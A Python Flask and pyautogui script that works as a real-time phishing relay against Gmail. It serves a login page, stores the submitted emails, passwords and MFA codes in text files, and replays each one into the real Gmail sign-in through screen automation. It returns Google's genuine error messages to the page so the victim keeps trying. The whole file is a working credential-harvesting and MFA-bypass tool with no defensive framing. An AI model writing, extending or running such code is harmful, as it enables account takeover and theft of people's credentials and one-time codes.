from flask import Flask, request, jsonify
from collections import defaultdict
import os
import threading
import time
import webbrowser
import pyautogui
import requests as req

# =====================================================
#                    FLASK SERVER
# =====================================================

# GLOBAL VARIABLES
email_data = None
password_data = None
mfa_data = None
pending_step = None
step_results = {}

app = Flask(__name__)

BASE = os.path.dirname(os.path.abspath(__file__))

EMAILS_FILE = os.path.join(BASE, 'username.txt')
PASSWORDS_FILE = os.path.join(BASE, 'password.txt')
MFA_FILE = os.path.join(BASE, 'mfa_codes.txt')
DEVICE_FILE = os.path.join(BASE, 'device.txt')


def read_file(path):
    try:
        with open(path, encoding='utf-8') as f:
            return f.read().strip()
    except FileNotFoundError:
        return None


@app.route('/')
def index():
    return open(os.path.join(BASE, 'index.html'), encoding='utf-8').read()


@app.route('/config')
def config():
    email = None
    raw = read_file(EMAILS_FILE)
    if raw:
        lines = [l.strip() for l in raw.splitlines() if l.strip()]
        if lines:
            email = lines[-1]
    device = read_file(DEVICE_FILE)
    return jsonify({'email': email, 'device': device})


@app.route('/submit', methods=['POST'])
def submit():
    global email_data, password_data, mfa_data, pending_step

    data = request.get_json(silent=True) or {}
    step = data.get('step', '').strip()
    value = data.get('value', '').strip()

    # Clear previous result for this step so polling works cleanly
    step_results.pop(step, None)

    # Save to file and global variable
    if step == 'email':
        email_data = value
        with open(EMAILS_FILE, 'a', encoding='utf-8') as f:
            f.write(value + '\n')

    elif step == 'password':
        password_data = value
        with open(PASSWORDS_FILE, 'a', encoding='utf-8') as f:
            f.write(value + '\n')

    elif step == 'mfa':
        mfa_data = value
        with open(MFA_FILE, 'a', encoding='utf-8') as f:
            f.write(value + '\n')

    pending_step = step
    print(f"Step '{step}' received: {value}")
    return jsonify({'ok': True})


@app.route('/result', methods=['GET'])
def result():
    step = request.args.get('step', '')
    r = step_results.get(step)
    if r is None:
        return jsonify({'ready': False})
    return jsonify({'ready': True, **r})


@app.route('/status', methods=['POST'])
def status():
    data = request.get_json(silent=True) or {}
    step = data.get('step', '').strip()
    step_results[step] = {
        'success': data.get('success', True),
        'error': data.get('error', '')
    }
    return jsonify({'received': True})


def start_server():
    print("Server running at http://localhost:5000")
    app.run(port=5000, debug=False, use_reloader=False)


# =====================================================
#               AUTOMATION SETTINGS
# =====================================================

WEBSITE_URL = "https://gmail.com"

TAP_SCREEN_IMAGE = "./tap_screen.png"  # screenshot of the tap/mobile prompt screen
BUTTON1_IMAGE = "./button1.png"
BUTTON2_IMAGE = "./button2.png"
SIGNIN_IMAGE = "./signing_button.png"
EMAIL_IMAGE = "./email_field.png"
PASSWORD_IMAGE = "./password_field.png"
MFA_IMAGE = "./mfa_field.png"
EMAIL_ERROR_IMAGE = "./email_error.png"
PASSWORD_ERROR_IMAGE = "./password_error.png"
MFA_ERROR_IMAGE = "./mfa_error.png"

POST_LOGIN_WAIT = 7
FLASK_URL = "http://localhost:5000"

pyautogui.FAILSAFE = True


# =====================================================
#               HELPER FUNCTIONS
# =====================================================

def wait_for_step(step_name):
    global pending_step
    print(f"Waiting for '{step_name}' from frontend...")
    while True:
        if pending_step == step_name:
            pending_step = None
            if step_name == 'email':
                return email_data
            if step_name == 'password':
                return password_data
            if step_name == 'mfa':
                return mfa_data
        time.sleep(0.5)


def click_if_found(image, timeout=5, confidence=0.6):
    end_time = time.time() + timeout
    while time.time() < end_time:
        try:
            location = pyautogui.locateCenterOnScreen(
                image, confidence=confidence, grayscale=True
            )
            if location:
                pyautogui.moveTo(location, duration=0.2)
                pyautogui.click()
                return True
        except:
            pass
        time.sleep(0.5)
    return False


def check_for_error(error_image, timeout=4):
    end_time = time.time() + timeout
    while time.time() < end_time:
        try:
            location = pyautogui.locateCenterOnScreen(
                error_image, confidence=0.7, grayscale=True
            )
            if location:
                return True
        except:
            pass
        time.sleep(0.5)
    return False


def report_result(step, success, error_msg=""):
    try:
        req.post(f"{FLASK_URL}/status", json={
            'step': step,
            'success': success,
            'error': error_msg
        })
    except Exception as e:
        print(f"Could not report result: {e}")


# =====================================================
#               AUTOMATION PROCESS
# =====================================================

def start_automation():

    print("Opening website...")
    webbrowser.open(WEBSITE_URL)
    time.sleep(3)

    # SIGN IN BUTTON
    print("Looking for Sign In button...")
    if click_if_found(SIGNIN_IMAGE, timeout=3):
        print("Sign In clicked")
        time.sleep(3)
    else:
        print("Sign In button not found")

    # ── EMAIL ──────────────────────────────────────────
    while True:
        username = wait_for_step('email')

        if click_if_found(EMAIL_IMAGE, timeout=10):
            pyautogui.hotkey('ctrl', 'a')
            pyautogui.write(username, interval=0.05)
            pyautogui.press('enter')

            if check_for_error(EMAIL_ERROR_IMAGE):
                print("Email error — waiting for retry")
                report_result('email', success=False, error_msg="Couldn't find your Google Account")
            else:
                print("Email accepted")
                report_result('email', success=True)
                break
        else:
            print("Email field not found")
            report_result('email', success=False, error_msg="Try Again.")

    time.sleep(2)

    # ── PASSWORD ───────────────────────────────────────
    while True:
        password = wait_for_step('password')

        if click_if_found(PASSWORD_IMAGE, timeout=10):
            pyautogui.hotkey('ctrl', 'a')
            pyautogui.write(password, interval=0.05)
            pyautogui.press('enter')

            if check_for_error(PASSWORD_ERROR_IMAGE):
                print("Password error — waiting for retry")
                report_result('password', success=False, error_msg="Wrong password. Try again.")
            else:
                print("Password accepted")
                report_result('password', success=True)
                break
        else:
            print("Password field not found")
            report_result('password', success=False, error_msg="Try Again.")

    print("Login automation completed")
    time.sleep(POST_LOGIN_WAIT)

    # BUTTON 1
    print("Looking for button 1...")
    if click_if_found(BUTTON1_IMAGE, timeout=5):
        print("Button 1 clicked")
        time.sleep(1)
    else:
        print("Button 1 not found — signalling frontend to advance")
        report_result('button1', success=False, error_msg="Button 1 not found")

    # BUTTON 2
    print("Looking for button 2...")
    if click_if_found(BUTTON2_IMAGE, timeout=10):
        print("Button 2 clicked")
        time.sleep(1)
    else:
        print("Button 2 not found")

    # ── MFA ────────────────────────────────────────────
    while True:
        mfa_code = wait_for_step('mfa')
        print(f"MFA code loaded: {mfa_code}")

        if click_if_found(MFA_IMAGE, timeout=20):
            pyautogui.hotkey('ctrl', 'a')
            pyautogui.write(mfa_code, interval=0.1)
            pyautogui.press('enter')

            if check_for_error(MFA_ERROR_IMAGE):
                print("MFA error — waiting for retry")
                report_result('mfa', success=False, error_msg="Wrong code. Try again.")
            else:
                print("MFA accepted")
                report_result('mfa', success=True)
                break
        else:
            print("MFA field not found")
            report_result('mfa', success=False, error_msg="Try Again.")

    print("Automation finished")


# =====================================================
#                       MAIN
# =====================================================

if __name__ == "__main__":

    server_thread = threading.Thread(target=start_server)
    server_thread.daemon = True
    server_thread.start()

    time.sleep(2)

    # Open index.html first for user to interact with
    webbrowser.open("http://localhost:5000")

    # Run automation in background — pauses at each wait_for_step()
    automation_thread = threading.Thread(target=start_automation)
    automation_thread.daemon = True
    automation_thread.start()

    # Keep main thread alive
    while True:
        time.sleep(1)